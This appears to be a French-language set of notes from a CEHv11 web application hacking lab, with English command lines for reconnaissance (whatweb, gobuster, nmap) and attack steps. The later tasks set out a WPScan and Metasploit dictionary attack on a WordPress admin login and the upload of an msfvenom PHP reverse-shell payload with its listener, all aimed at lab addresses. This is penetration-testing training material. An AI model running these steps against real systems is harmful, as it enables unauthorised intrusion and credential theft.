## Tâche 2 : effectuer une reconnaissance d'application Web à l'aide de WhatWeb
WhatWeb identifie les sites Web et reconnaît les technologies Web, y compris les systèmes de gestion de contenu (CMS), les plateformes de blogs, les packages de statistiques et d'analyse, les bibliothèques JavaScript, les serveurs Web et les appareils intégrés. Il identifie également les numéros de version, les adresses e-mail, les identifiants de compte, les modules de framework Web, les erreurs SQL, etc. 

`whatweb [Target Web Application]`

` tapez whatweb -v [Target Web Application]`

`whatweb --log-verbose=MovieScope_Report www.moviescope.com`

## Tâche 3 : effectuer une analyse Web à l'aide de OWASP ZAP 
OWASP Zed Attack Proxy (ZAP) est un outil de test de pénétration intégré pour trouver des vulnérabilités dans les applications Web. Il propose des scanners automatisés ainsi qu'un ensemble d'outils qui vous permettent de trouver manuellement les vulnérabilités de sécurité. ZAP fournit des fonctionnalités pour une gamme de niveaux de compétence, des développeurs aux testeurs novices en matière de tests de sécurité, en passant par les spécialistes des tests de sécurité. 

## Tâche 4 : Détecter les équilibreurs de charge à l'aide de divers outils 
Les organisations utilisent des équilibreurs de charge pour répartir la charge du serveur Web sur plusieurs serveurs et augmenter la productivité et la fiabilité des applications Web. Généralement, il existe deux types d'équilibreurs de charge, à savoir les équilibreurs de charge DNS (équilibreurs de charge de couche 4) et les équilibreurs de charge http (équilibreurs de charge de couche 7). Vous pouvez utiliser divers outils tels que le détecteur de creusement et d'équilibrage de charge (lbd) pour détecter les équilibreurs de charge de l'organisation cible ainsi que leurs adresses IP réelles. 

`tapez dig yahoo.com et appuyez sur Entrée . `

`tapez lbd yahoo.com et appuyez sur Entrée . `

## Tâche 5 : Identifier les répertoires du serveur Web

` nmap -sV --script=http-enum [domaine cible ou adresse IP]`

`gobuster dir -u [Site Web cible] -w /home/attaquant/Desktop/common.txt`

## Tâche 6 : effectuer une analyse des vulnérabilités des applications Web à l'aide de Vega 
Vega est un scanner d'applications Web utilisé pour tester la sécurité des applications Web. Il vous aide à trouver et à valider l'injection SQL, XSS, les informations sensibles divulguées par inadvertance et d'autres vulnérabilités. 

## Tâche 7 : Identifier la vulnérabilité de détournement de clic à l'aide d'iframe 
Le détournement de clic, également connu sous le nom d'"attaque de réparation de l'interface utilisateur", se produit lorsqu'un attaquant utilise plusieurs couches transparentes ou opaques pour inciter un utilisateur à cliquer sur un bouton ou un lien sur une autre page alors qu'il a l'intention de cliquer sur la page de niveau supérieur. Ainsi, l'attaquant « détourne » les clics destinés à la page de niveau supérieur et les achemine vers une autre page, très probablement détenue par une autre application, un autre domaine ou les deux. 

## Tâche 1 : effectuer une attaque par force brute à l'aide de Burp Suite
Burp Suite est une plate-forme intégrée pour effectuer des tests de sécurité des applications Web. Il dispose de divers outils qui fonctionnent ensemble pour prendre en charge l'ensemble du processus de test, de la cartographie et de l'analyse initiales de la surface d'attaque d'une application à la recherche et à l'exploitation des vulnérabilités de sécurité. Burp Suite contient des composants clés tels qu'un proxy d'interception, une araignée sensible aux applications, un scanner d'applications Web avancé, un outil anti-intrusion, un outil répéteur et un outil séquenceur. 

## Tâche 2 : Effectuez une modification des paramètres à l'aide de Burp Suite
Une attaque de falsification des paramètres Web implique la manipulation des paramètres échangés entre le client et le serveur pour modifier les données d'application telles que les informations d'identification et les autorisations de l'utilisateur, le prix et la quantité de produits. 

## Tâche 3 : Exploiter la falsification des paramètres et les vulnérabilités XSS dans les applications Web
La falsification de paramètres est une forme simple d'attaque visant directement la logique métier d'une application. Une attaque de falsification de paramètres exploite les vulnérabilités des mécanismes de validation d'intégrité et de logique qui peuvent entraîner l'exploitation d'injection XSS ou SQL.

Les attaques XSS exploitent les vulnérabilités des pages Web générées dynamiquement, ce qui permet aux attaquants malveillants d'injecter un script côté client dans les pages Web consultées par d'autres utilisateurs. Les attaquants injectent du code JavaScript, VBScript, ActiveX, HTML ou Flash malveillant pour l'exécution sur le système d'une victime en le cachant dans des requêtes légitimes.

Bien que la mise en œuvre d'une routine de sécurité des applications stricte, des paramètres et de la validation des entrées puisse minimiser la falsification des paramètres et les vulnérabilités XSS, de nombreux sites Web et applications Web sont toujours vulnérables à ces menaces de sécurité.

Attaquer les applications Web par la falsification des paramètres et les vulnérabilités XSS est l'une des étapes qu'un attaquant prend pour tenter de compromettre la sécurité d'une application Web. Un hacker éthique expert et un testeur de stylo doivent être conscients des différentes méthodes de falsification de paramètres et XSS qui peuvent être utilisées par un attaquant pour pirater des applications Web. 

## Tâche 4 : Effectuer une attaque CSRF (Cross-site Request Forgery) 
CSRF, également connu sous le nom d'attaque en un clic, se produit lorsqu'un pirate demande au navigateur Web d'un utilisateur d'envoyer une demande au site Web vulnérable via une page Web malveillante. Les sites Web financiers contiennent généralement des vulnérabilités CSRF. Habituellement, les attaquants extérieurs ne peuvent pas accéder aux intranets d'entreprise, CSRF est donc l'une des méthodes utilisées pour pénétrer dans ces réseaux. L'incapacité des applications Web à différencier une demande faite à l'aide d'un code malveillant d'une demande authentique l'expose à l'attaque CSRF. Ces attaques exploitent les vulnérabilités des pages Web qui permettent à un attaquant de forcer le navigateur d'un utilisateur sans méfiance à envoyer des requêtes malveillantes qu'il n'avait pas l'intention de faire.

`wpscan --api-token [API Token from Step#25] --url http://10.10.10.16:8080/CEH --plugins-detection aggressive --enumerate vp and press Enter.`

## Tâche 5 : Énumérer et pirater une application Web à l'aide de WPScan et Metasploit 
Le framework Metasploit est une boîte à outils de test d'intrusion, une plate-forme de développement d'exploits et un outil de recherche qui comprend des centaines d'exploits à distance fonctionnels pour une variété de plates-formes. Il aide les testeurs de stylet à vérifier les vulnérabilités et à gérer les évaluations de sécurité.

Dans cette tâche, nous allons effectuer plusieurs attaques sur un site Web PHP vulnérable (WordPress) dans le but d'obtenir des informations sensibles telles que des noms d'utilisateur et des mots de passe. Vous apprendrez également à utiliser l'outil WPScan pour énumérer les noms d'utilisateur sur un site Web WordPress et à déchiffrer les mots de passe en effectuant une attaque par dictionnaire à l'aide d'un module auxiliaire msf. 

`wpscan --api-token [API Token] --url http://10.10.10.16:8080/CEH --enumerate u et appuyez sur Entrée . `

`Type msfconsole`

` type use auxiliary/scanner/http/wordpress_login_enum and press Enter. `

`type show options, and press Enter. `

`Type set PASS_FILE /home/attacker/Desktop/CEHv11 Module 14 Hacking Web Applications/Wordlist/password.txt and press Enter to set the file containing the passwords. (here, we are using the password.txt password file).`

`Type set RHOSTS [IP Address of Windows Server 2016] (here, 10.10.10.16) and press Enter to set the target IP address. (Here, the IP address of Windows Server 2016 is 10.10.10.16).`

`Type set RPORT 8080 and press Enter to set the target port.`

`Type set TARGETURI http://[IP Address of Windows Server 2016]:8080/CEH and press Enter to set the base path to the WordPress website (Here, the IP address of Windows Server 2016 is 10.10.10.16).`

`Type set USERNAME admin and press Enter to set the username as admin.`

`Type run and press Enter `

## Task 6: Exploit a Remote Command Execution Vulnerability to Compromise a Target Web Server
![image](https://user-images.githubusercontent.com/66558590/170876645-2b825f45-cf38-45a9-a74f-b9bdd0ad92b6.png)

## Tâche 7 : Exploiter une vulnérabilité de téléchargement de fichiers à différents niveaux de sécurité

`type msfvenom -p php/meterpreter/reverse_tcp LHOST=[IP Address of Host Machine] LPORT=4444 -f raw and press Enter.`

`type msfvenom -p php/meterpreter/reverse_tcp LHOST=[IP Address of Host Machine] LPORT=3333 -f raw and press Enter.`

`pluma upload.php and paste`

`msfconsole `

`type use exploit/multi/handler`

`Type set payload php/meterpreter/reverse_tcp and press Enter`

`Type set LHOST 10.10.10.13 and press Enter`

`Type set LPORT 4444 and press Enter`

`Type run and press Enter to start the listener`

uploader le fichier et le lancer sur le navigateur
